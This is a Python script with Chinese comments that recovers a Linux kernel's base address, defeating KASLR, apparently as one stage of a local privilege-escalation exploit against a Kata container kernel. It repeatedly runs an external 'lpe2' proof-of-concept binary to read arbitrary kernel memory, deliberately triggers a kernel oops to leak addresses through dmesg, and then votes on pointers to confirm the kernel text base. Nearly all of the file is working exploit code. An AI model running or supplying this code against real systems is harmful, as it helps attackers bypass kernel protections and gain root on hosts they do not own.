#!/usr/bin/env python3
"""快速基址自举（几秒级）：
1) 从 dmesg 找可写的 slab 锚点（自读校验）
2) 读锚点附近 64/256KB，收集"文本形状"指针（低 24 位 0x81..0x85）
3) 用 (v & ~0xffffffff)|0x81000000 投票得候选，读镜像头校验
"""
import os, re, struct, subprocess, sys

POC = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc"
LPE = POC + "/bin/lpe2"
HDR = b"\xfc\x0f\x01\x15\xa0\x2b\x26\x03"
TAIL = (0x81000000, 0x82000000, 0x83000000, 0x84000000, 0x85000000)

def dump(anchor, base, ln, out="/tmp/f4.bin"):
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump", DUMP_BASE=hex(base),
               DUMP_LEN=str(ln), GAP_SKIP=str(ln), OUTFILE=out)
    for _ in range(2):
        if os.path.exists(out): os.remove(out)
        subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=120)
        if os.path.exists(out):
            d = open(out, "rb").read()
            if d: return d
    return b""

def dmesg():
    return subprocess.run("dmesg", shell=True, capture_output=True, text=True).stdout

def candidates(t):
    out, seen = [], set()
    for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", t):
        v = int(x, 16)
        if not (0xffff800000000000 <= v < 0xffffffff00000000): continue
        v &= ~0xfff
        if v not in seen: seen.add(v); out.append(v)
    return out

def find_anchor(t):
    for a in candidates(t)[:10]:
        d = dump(a, a, 8)
        if len(d) >= 8: return a
    return 0

def vote(buf):
    cs = {}
    for i in range(0, len(buf) - 8, 8):
        v = struct.unpack_from("<Q", buf, i)[0]
        if not (0xffff800000000000 <= v < 0xffffffffffffffff): continue
        if (v & 0xff000000) not in TAIL: continue
        b = (v & ~0xffffffff) | 0x81000000
        if 0 <= v - b < 0x2500000: cs[b] = cs.get(b, 0) + 1
    return cs

def main():
    t = dmesg()
    anchor = find_anchor(t)
    if not anchor:
        print("[*] 无可用锚点，制造一次 oops")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        anchor = find_anchor(dmesg())
    if not anchor: print("[!] 无可用锚点"); return 1
    print("[*] 锚点 %016x" % anchor)

    # 多锚点 × 4KB 小窗口累计投票（小窗口避免跨未映射页）
    total, work = {}, []
    for a in candidates(t)[:10]:
        d = dump(a, a, 0x1000)
        if len(d) < 512: continue
        work.append(a); total.update({k: total.get(k, 0) + v for k, v in vote(d).items()})
    if not total:
        for a in work[:3]:
            d = dump(a, a, 0x10000)
            if len(d) >= 512: total.update(vote(d))
    if not total:
        print("[!] 所有锚点窗口无文本指针（锚点 %d 个）" % len(work)); return 1
    top = sorted(total.items(), key=lambda kv: -kv[1])[:4]
    print("[*] 累计候选: %s" % " ".join("%x(%d)" % (k, n) for k, n in top))
    for b, n in top:
        for a in work[:2]:
            if dump(a, b, 32)[:len(HDR)] == HDR:
                print("[+] BASE=%016x  (%d 票)" % (b, n)); return 0
    print("[!] 未确认"); return 1

sys.exit(main())
